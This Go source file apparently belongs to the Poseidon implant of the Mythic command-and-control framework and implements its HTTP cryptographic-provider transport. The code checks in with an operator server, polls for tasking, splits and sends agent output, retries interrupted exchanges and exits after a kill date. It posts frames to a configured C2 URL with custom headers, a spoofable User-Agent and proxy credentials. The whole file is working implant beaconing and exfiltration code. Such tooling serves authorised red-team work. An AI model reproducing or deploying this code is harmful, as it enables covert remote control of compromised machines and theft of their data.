//go:build (linux || darwin) && http

package profiles

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"time"

	"github.com/MythicAgents/poseidon/Payload_Type/poseidon/agent_code/pkg/cryptoprovider"
	"github.com/MythicAgents/poseidon/Payload_Type/poseidon/agent_code/pkg/responses"
	"github.com/MythicAgents/poseidon/Payload_Type/poseidon/agent_code/pkg/utils"
	"github.com/MythicAgents/poseidon/Payload_Type/poseidon/agent_code/pkg/utils/structs"
)

// providerResponseTimeout bounds the wait for a reply's headers after the
// request is sent. One agent message can take Mythic up to three 10-second
// attempts each to open and to seal it, plus forwarding through the C2
// profile. Body transfer has no deadline, so large frames on slow links can
// finish, as with Poseidon's other HTTP requests. A retry after a timeout gets
// the result Mythic saved for the identical request.
const providerResponseTimeout = 90 * time.Second

// maxProviderFrameBytes is the largest provider message Mythic's provider API
// allows. It bounds responses for a provider without a plaintext limit.
const maxProviderFrameBytes = 64 << 20

// providerFrameAllowance is the room left for a provider's authentication and
// framing around a plaintext of MaxPlaintext bytes.
const providerFrameAllowance = 64 << 10

// maxProviderHTTPResponseBytes bounds a provider response body: the route UUID
// and one provider frame inside Mythic's base64 envelope. The provider's
// plaintext limit applies in both directions, so a server frame holds at most
// maxPlaintext bytes of plaintext. Providers still enforce their own limits.
func maxProviderHTTPResponseBytes(maxPlaintext int) int {
	frame := maxProviderFrameBytes
	if maxPlaintext > 0 && maxPlaintext <= maxProviderFrameBytes-providerFrameAllowance {
		frame = maxPlaintext + providerFrameAllowance
	}
	return base64.StdEncoding.EncodedLen(frame + 36)
}

func readProviderHTTPResponse(body io.Reader, limit int) ([]byte, error) {
	data, err := io.ReadAll(io.LimitReader(body, int64(limit)+1))
	if err != nil {
		return nil, err
	}
	if len(data) > limit {
		return nil, errors.New("HTTP cryptographic provider response exceeds transport limit")
	}
	return data, nil
}

// httpProvider is the HTTP profile's crypto provider state.
type httpProvider struct {
	session cryptoprovider.Session
	client  *http.Client
	// backlog holds the parts of a split poll still waiting to be sent. It
	// lives on the profile, so a stop and restart keeps it.
	backlog []structs.MythicMessage
}

// startCryptoProvider replaces the AES key and key exchange with the crypto
// provider that the initial configuration selects, if any.
func (c *C2HTTP) startCryptoProvider(initialConfig []byte) {
	if session := newProfileCryptoProvider(initialConfig, "HTTP"); session != nil {
		c.provider = &httpProvider{session: session}
		c.Key = ""
		c.ExchangingKeys = false
	}
}

func (c *C2HTTP) providerCheckIn() structs.CheckInMessageResponse {
	for !c.ShouldStop {
		if err := c.provider.session.Register(c.providerRoundTrip); err != nil {
			utils.PrintDebug(fmt.Sprintf("HTTP provider registration failed: %v\n", err))
			if c.provider.session.Failed() {
				c.ShouldStop = true
				return structs.CheckInMessageResponse{}
			}
			c.Sleep()
			continue
		}
		body, err := json.Marshal(CreateCheckinMessage())
		if err != nil {
			c.Sleep()
			continue
		}
		reply, callback, err := c.provider.session.CheckIn(body, c.providerRoundTrip)
		if err != nil {
			utils.PrintDebug(fmt.Sprintf("HTTP provider check-in failed: %v\n", err))
			if c.provider.session.Failed() {
				c.ShouldStop = true
				return structs.CheckInMessageResponse{}
			}
			c.Sleep()
			continue
		}
		var result structs.CheckInMessageResponse
		if err = json.Unmarshal(reply, &result); err != nil {
			c.ShouldStop = true
			return structs.CheckInMessageResponse{}
		}
		SetMythicID(callback)
		return result
	}
	return structs.CheckInMessageResponse{}
}

// nextPollMessage returns the next message to poll with. With a provider, an
// assembled poll larger than its plaintext limit is split, and the remaining
// parts go out on the following iterations before anything new is collected.
func (c *C2HTTP) nextPollMessage() *structs.MythicMessage {
	if c.provider == nil {
		return responses.CreateMythicPollMessage()
	}
	if len(c.provider.backlog) == 0 {
		limits := responses.NewOutboundLimits(c.provider.session.MaxPlaintext(), false, GetMythicID())
		c.provider.backlog = responses.SplitOutbound(*responses.CreateMythicPollMessage(), limits)
	}
	next := c.provider.backlog[0]
	c.provider.backlog = c.provider.backlog[1:]
	return &next
}

// pollBacklogged reports parts of a split poll still waiting to be sent.
func (c *C2HTTP) pollBacklogged() bool {
	return c.provider != nil && len(c.provider.backlog) > 0
}

func (c *C2HTTP) providerSendMessage(plaintext []byte) []byte {
	// Delegates remain opaque inside the egress message. Exchange retains the
	// complete plaintext and its ciphertext across retries, including delegated
	// registration, tasking, and responses.
	for !c.ShouldStop {
		response, exchangeErr := c.provider.session.Exchange(plaintext, c.providerRoundTrip)
		if exchangeErr == nil {
			return response
		}
		utils.PrintDebug(fmt.Sprintf("HTTP provider exchange failed: %v\n", exchangeErr))
		if errors.Is(exchangeErr, cryptoprovider.ErrMessageRejected) {
			// Retrying cannot succeed; the session stays usable for later messages.
			return nil
		}
		if c.provider.session.Failed() {
			c.ShouldStop = true
			return nil
		}
		c.Sleep()
	}
	return nil
}

// resumeProviderExchange finishes a poll that a stop interrupted, before the
// restarted profile collects another outbound message. The decrypted reply
// still reaches the normal task handler.
func (c *C2HTTP) resumeProviderExchange() {
	if c.provider == nil {
		return
	}
	for !c.ShouldStop {
		reply, err := c.provider.session.Resume(c.providerRoundTrip)
		if err == nil {
			var taskReply structs.MythicMessageResponse
			if len(reply) > 0 && json.Unmarshal(reply, &taskReply) == nil {
				responses.HandleInboundMythicMessageFromEgressChannel <- taskReply
			}
			return
		}
		utils.PrintDebug(fmt.Sprintf("HTTP provider resume failed: %v\n", err))
		if c.provider.session.Failed() {
			c.ShouldStop = true
			return
		}
		c.Sleep()
	}
}

// providerRoundTrip sends one complete frame once. Its callers retry after a
// sleep, and the session resends the same frame until it gets an
// authenticated reply, so a failed attempt never discards a message. Mythic
// returns the saved result of an identical request, so a lost HTTP reply is
// fetched without repeating the provider operation. Returning each failure
// lets the session start a fresh registration when establishment keeps failing.
func (c *C2HTTP) providerRoundTrip(frame []byte) ([]byte, error) {
	if c.provider.client == nil {
		transport := tr.Clone()
		transport.GetProxyConnectHeader = func(context.Context, *url.URL, string) (http.Header, error) {
			headers := transport.ProxyConnectHeader.Clone()
			if userAgent, ok := c.HeaderList["User-Agent"]; ok {
				if headers == nil {
					headers = make(http.Header)
				}
				headers.Set("User-Agent", userAgent)
			}
			return headers, nil
		}
		transport.ResponseHeaderTimeout = providerResponseTimeout
		if c.ProxyURL != "" {
			proxyURL, err := url.Parse(c.ProxyURL)
			if err != nil {
				return nil, err
			}
			transport.Proxy = http.ProxyURL(proxyURL)
		} else if !c.ProxyBypass {
			transport.Proxy = http.ProxyFromEnvironment
		} else {
			transport.Proxy = nil
		}
		c.provider.client = &http.Client{
			Transport: transport,
			// Redirects can change POST semantics or expose a pinned-provider
			// registration to an unrelated endpoint. Retry the configured URL.
			CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
		}
	}
	defer c.provider.client.CloseIdleConnections()
	if c.ShouldStop {
		return nil, errors.New("HTTP cryptographic provider transport stopped")
	}
	if time.Now().After(c.Killdate) {
		os.Exit(1)
	}
	request, err := http.NewRequest(http.MethodPost, c.BaseURL+c.PostURI, bytes.NewReader(frame))
	if err != nil {
		return nil, err
	}
	for name, value := range c.HeaderList {
		switch name {
		case "Host":
			request.Host = value
		case "Content-Length":
			continue
		default:
			request.Header.Set(name, value)
		}
	}
	if c.ProxyUser != "" && c.ProxyPass != "" {
		request.SetBasicAuth(c.ProxyUser, c.ProxyPass)
		request.Header.Set("Proxy-Authorization", "Basic "+base64.StdEncoding.EncodeToString([]byte(c.ProxyUser+":"+c.ProxyPass)))
	}
	response, err := c.provider.client.Do(request)
	if err != nil {
		return nil, err
	}
	defer response.Body.Close()
	// Bound HTTP response allocation by one frame of the provider session.
	body, err := readProviderHTTPResponse(response.Body, maxProviderHTTPResponseBytes(c.provider.session.MaxPlaintext()))
	if err != nil {
		return nil, err
	}
	if response.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("HTTP cryptographic provider request failed with status %d", response.StatusCode)
	}
	return body, nil
}
